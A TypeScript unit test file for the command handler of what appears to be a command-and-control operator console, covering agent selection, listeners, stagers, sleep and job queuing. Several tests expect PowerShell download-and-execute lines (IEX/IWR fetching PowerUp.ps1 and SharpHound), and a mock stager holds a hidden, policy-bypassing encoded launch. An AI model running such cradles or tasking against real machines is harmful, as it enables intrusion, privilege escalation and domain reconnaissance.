import { describe, it, expect, vi, beforeEach } from "vitest";
import { dispatch, type CommandContext } from "../components/command/CommandHandler";
import type { Agent, Listener } from "../api/types";

const AGENTS: Agent[] = [
  {
    id: "aaaa-1111-2222-3333",
    hostname: "DC01",
    username: "admin",
    pid: 1234,
    ip: "10.0.0.5",
    first_seen: "",
    last_seen: "",
    cwd: "",
    domain: "CORP",
    arch: "x64",
    proc: "powershell",
    sleep: 2,
    os: "windows",
  },
  {
    id: "bbbb-4444-5555-6666",
    hostname: "WEB01",
    username: "svc",
    pid: 5678,
    ip: "10.0.0.10",
    first_seen: "",
    last_seen: "",
    cwd: "",
    domain: "CORP",
    arch: "x64",
    proc: "powershell",
    sleep: 2,
    os: "windows",
  },
];

const LISTENERS: Listener[] = [
  {
    id: "cccc-7777-8888-9999",
    name: "https-443",
    bind_host: "0.0.0.0",
    bind_port: 443,
    callback_host: "10.0.0.1",
    callback_port: 443,
    tls: true,
    alive: true,
    url: "https://0.0.0.0:443",
  },
];

function makeCtx(overrides: Partial<CommandContext> = {}): CommandContext {
  return {
    client: {
      resolveAgent: (token: string, agents: Agent[]) => {
        const map: Record<string, string> = {
          "1": "aaaa-1111-2222-3333",
          "2": "bbbb-4444-5555-6666",
          "aaaa-111": "aaaa-1111-2222-3333",
        };
        return map[token] ?? null;
      },
      resolveListener: (token: string) => {
        const map: Record<string, string> = {
          "1": "cccc-7777-8888-9999",
          "cccc-777": "cccc-7777-8888-9999",
        };
        return map[token] ?? null;
      },
      enqueue: vi.fn().mockResolvedValue({ id: "job-1234-5678", op: "whoami" }),
      deleteAgent: vi.fn().mockResolvedValue({ status: "deleted", id: "aaaa-1111-2222-3333" }),
      deleteListener: vi.fn().mockResolvedValue({ status: "deleted" }),
      getStatus: vi.fn().mockResolvedValue({
        agents: 2,
        queue: 1,
        jobs_total: 5,
        listeners: 1,
        pending: 1,
        dispatched: 0,
        completed: 3,
        failed: 1,
      }),
      createListener: vi.fn().mockResolvedValue({
        id: "new-listener-id",
        name: "listener-8443",
        url: "https://0.0.0.0:8443",
      }),
      getStager: vi.fn().mockResolvedValue({
        listener: { name: "https-443", tls: true },
        url: "https://10.0.0.1:443/agent.ps1",
        download_cradle: "IEX ...",
        invoke_webrequest: "IEX (iwr ...)",
        encoded_command: "powershell -ep bypass -w hidden -enc ABC123",
        start_process: "Start-Process ...",
        wmi_create: "Invoke-WmiMethod ...",
        schtasks: "schtasks /create ...",
      }),
    } as unknown as CommandContext["client"],
    agents: AGENTS,
    listeners: LISTENERS,
    selectedAgentId: null,
    selectAgent: vi.fn(),
    ...overrides,
  };
}

// ── Basic commands ──────────────────────────────────────────────────

describe("CommandHandler", () => {
  it("empty line", () => {
    const result = dispatch("", makeCtx());
    expect(result).toHaveProperty("success", true);
  });

  it("help", () => {
    const result = dispatch("help", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "help");
    expect((result as { message: string }).message).toContain("agents");
    expect((result as { message: string }).message).toContain("listeners");
  });

  it("quit", () => {
    const result = dispatch("quit", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "quit");
  });

  it("exit", () => {
    const result = dispatch("exit", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "quit");
  });

  it("clear", () => {
    const result = dispatch("clear", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "clear");
  });

  it("unknown command", () => {
    const result = dispatch("foobar", makeCtx());
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("unknown command");
  });

  // ── Agents ──────────────────────────────────────────────────────

  it("agents list", () => {
    const result = dispatch("agents", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "show_agents");
    expect((result as { data: unknown[] }).data).toHaveLength(2);
  });

  it("agents empty", () => {
    const result = dispatch("agents", makeCtx({ agents: [] }));
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message.toLowerCase()).toContain("no agents");
  });

  // ── Select agent ──────────────────────────────────────────────────

  it("select by index", () => {
    const selectAgent = vi.fn();
    const result = dispatch("select 1", makeCtx({ selectAgent }));
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "select");
    expect((result as { message: string }).message).toContain("admin@DC01");
    expect(selectAgent).toHaveBeenCalledWith("aaaa-1111-2222-3333");
  });

  it("select no arg", () => {
    const result = dispatch("select", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("select not found", () => {
    const ctx = makeCtx();
    (ctx.client.resolveAgent as unknown as ReturnType<typeof vi.fn>) = vi.fn().mockReturnValue(null);
    ctx.client.resolveAgent = () => null;
    const result = dispatch("select 99", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("no such agent");
  });

  // ── Agent mode ──────────────────────────────────────────────────

  it("agent mode enqueue", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("whoami", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith("aaaa-1111-2222-3333", "whoami");
  });

  it("agent mode exit", () => {
    const selectAgent = vi.fn();
    const result = dispatch("exit", makeCtx({ selectedAgentId: "aaaa-1111-2222-3333", selectAgent }));
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "deselect");
    expect(selectAgent).toHaveBeenCalledWith(null);
  });

  it("agent mode quit", () => {
    const selectAgent = vi.fn();
    const result = dispatch("quit", makeCtx({ selectedAgentId: "aaaa-1111-2222-3333", selectAgent }));
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "deselect");
  });

  // ── Delete agent ──────────────────────────────────────────────────

  it("delagent", async () => {
    const result = await dispatch("delagent 1", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message.toLowerCase()).toContain("deleted");
  });

  it("delagent no arg", () => {
    const result = dispatch("delagent", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("delagent not found", () => {
    const ctx = makeCtx();
    ctx.client.resolveAgent = () => null;
    const result = dispatch("delagent 99", ctx);
    expect(result).toHaveProperty("success", false);
  });

  it("delagent exception", async () => {
    const ctx = makeCtx();
    (ctx.client.deleteAgent as ReturnType<typeof vi.fn>).mockRejectedValue(new Error("server error"));
    const result = await dispatch("delagent 1", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("delete failed");
  });

  // ── Status ──────────────────────────────────────────────────────

  it("status", async () => {
    const result = await dispatch("status", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message).toContain("agents=2");
    expect((result as { message: string }).message).toContain("pending=1");
  });

  it("status exception", async () => {
    const ctx = makeCtx();
    (ctx.client.getStatus as ReturnType<typeof vi.fn>).mockRejectedValue(new Error("timeout"));
    const result = await dispatch("status", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("status failed");
  });

  // ── Listeners ─────────────────────────────────────────────────────

  it("listeners", () => {
    const result = dispatch("listeners", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "show_listeners");
    expect((result as { data: unknown[] }).data).toHaveLength(1);
  });

  it("listeners empty", () => {
    const result = dispatch("listeners", makeCtx({ listeners: [] }));
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message.toLowerCase()).toContain("no listeners");
  });

  // ── Listener create ───────────────────────────────────────────────

  it("listener create", async () => {
    const ctx = makeCtx();
    const result = await dispatch(
      "listener create --bind-port 8443 --callback-host 10.0.0.1 --tls",
      ctx,
    );
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message.toLowerCase()).toContain("created");
    expect(ctx.client.createListener).toHaveBeenCalled();
  });

  it("listener create bad args", () => {
    const result = dispatch("listener create", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("listener create exception", async () => {
    const ctx = makeCtx();
    (ctx.client.createListener as ReturnType<typeof vi.fn>).mockRejectedValue(new Error("port in use"));
    const result = await dispatch(
      "listener create --bind-port 8443 --callback-host 10.0.0.1",
      ctx,
    );
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("create failed");
  });

  // ── Listener delete ───────────────────────────────────────────────

  it("listener delete", async () => {
    const result = await dispatch("listener delete 1", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect((result as { message: string }).message.toLowerCase()).toContain("deleted");
  });

  it("listener delete not found", () => {
    const ctx = makeCtx();
    ctx.client.resolveListener = () => null;
    const result = dispatch("listener delete 99", ctx);
    expect(result).toHaveProperty("success", false);
  });

  it("listener delete exception", async () => {
    const ctx = makeCtx();
    (ctx.client.deleteListener as ReturnType<typeof vi.fn>).mockRejectedValue(new Error("not responding"));
    const result = await dispatch("listener delete 1", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("delete failed");
  });

  // ── Listener sub-command edge cases ───────────────────────────────

  it("listener unknown subcommand", () => {
    const result = dispatch("listener foobar", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("listener no subcommand", () => {
    const result = dispatch("listener", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("listener delete no arg", () => {
    const result = dispatch("listener delete", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  // ── Stager ────────────────────────────────────────────────────────

  it("stager", () => {
    const result = dispatch("stager 1", makeCtx());
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "navigate_payloads");
    expect((result as { data: { listenerId: string } }).data.listenerId).toBe(LISTENERS[0].id);
  });

  it("stager no arg", () => {
    const result = dispatch("stager", makeCtx());
    expect(result).toHaveProperty("success", false);
  });

  it("stager not found", () => {
    const ctx = makeCtx();
    ctx.client.resolveListener = () => null;
    const result = dispatch("stager 99", ctx);
    expect(result).toHaveProperty("success", false);
  });

  // ── execute-script ─────────────────────────────────────────────────

  it("execute-script without agent selected", () => {
    const result = dispatch("execute-script http://10.0.0.1/PowerUp.ps1 Invoke-AllChecks", makeCtx());
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message).toContain("Unknown command");
  });

  it("execute-script without URL", () => {
    const result = dispatch("execute-script", makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" }));
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message).toContain("Usage");
  });

  it("execute-script with URL and command", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("execute-script http://10.0.0.1/PowerUp.ps1 Invoke-AllChecks", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith(
      "aaaa-1111-2222-3333",
      "IEX (IWR 'http://10.0.0.1/PowerUp.ps1' -UseBasicParsing).Content; Invoke-AllChecks",
    );
  });

  it("execute-script with URL only (no command)", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("execute-script http://10.0.0.1/script.ps1", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith(
      "aaaa-1111-2222-3333",
      "IEX (IWR 'http://10.0.0.1/script.ps1' -UseBasicParsing).Content",
    );
  });

  it("execute-script with URL and multi-word command", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch(
      "execute-script http://10.0.0.1/SharpHound.ps1 Invoke-BloodHound -CollectionMethod All",
      ctx,
    );
    expect(result).toHaveProperty("success", true);
    expect(ctx.client.enqueue).toHaveBeenCalledWith(
      "aaaa-1111-2222-3333",
      "IEX (IWR 'http://10.0.0.1/SharpHound.ps1' -UseBasicParsing).Content; Invoke-BloodHound -CollectionMethod All",
    );
  });

  // ── execute-script URL escaping ──────────────────────────────────

  it("execute-script escapes single quotes in URL", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("execute-script http://example.com/test's.ps1 Invoke-Check", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith(
      "aaaa-1111-2222-3333",
      "IEX (IWR 'http://example.com/test''s.ps1' -UseBasicParsing).Content; Invoke-Check",
    );
  });

  it("execute-script escapes single quotes in URL (no command)", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("execute-script http://10.0.0.1/it's-a-test.ps1", ctx);
    expect(result).toHaveProperty("success", true);
    expect(ctx.client.enqueue).toHaveBeenCalledWith(
      "aaaa-1111-2222-3333",
      "IEX (IWR 'http://10.0.0.1/it''s-a-test.ps1' -UseBasicParsing).Content",
    );
  });

  // ── Agent mode enqueue exception ──────────────────────────────────

  it("agent mode enqueue exception", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    (ctx.client.enqueue as ReturnType<typeof vi.fn>).mockRejectedValue(new Error("connection refused"));
    const result = await dispatch("whoami", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("enqueue failed");
  });

  // ── Sleep command fractional seconds (C1) ──────────────────────────

  it("sleep with integer seconds", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("sleep 5", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith("aaaa-1111-2222-3333", "__sleep__ 5");
  });

  it("sleep with fractional seconds (C1)", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("sleep 1.5", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith("aaaa-1111-2222-3333", "__sleep__ 1.5");
  });

  it("sleep with sub-second fractional value (C1)", async () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = await dispatch("sleep 0.25", ctx);
    expect(result).toHaveProperty("success", true);
    expect(result).toHaveProperty("action", "job_queued");
    expect(ctx.client.enqueue).toHaveBeenCalledWith("aaaa-1111-2222-3333", "__sleep__ 0.25");
  });

  it("sleep rejects non-numeric input", () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = dispatch("sleep abc", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message).toContain("Usage");
  });

  it("sleep rejects no argument", () => {
    const ctx = makeCtx({ selectedAgentId: "aaaa-1111-2222-3333" });
    const result = dispatch("sleep", ctx);
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message).toContain("Usage");
  });

  it("sleep requires agent selection", () => {
    const result = dispatch("sleep 5", makeCtx());
    expect(result).toHaveProperty("success", false);
    expect((result as { message: string }).message.toLowerCase()).toContain("unknown command");
  });
});
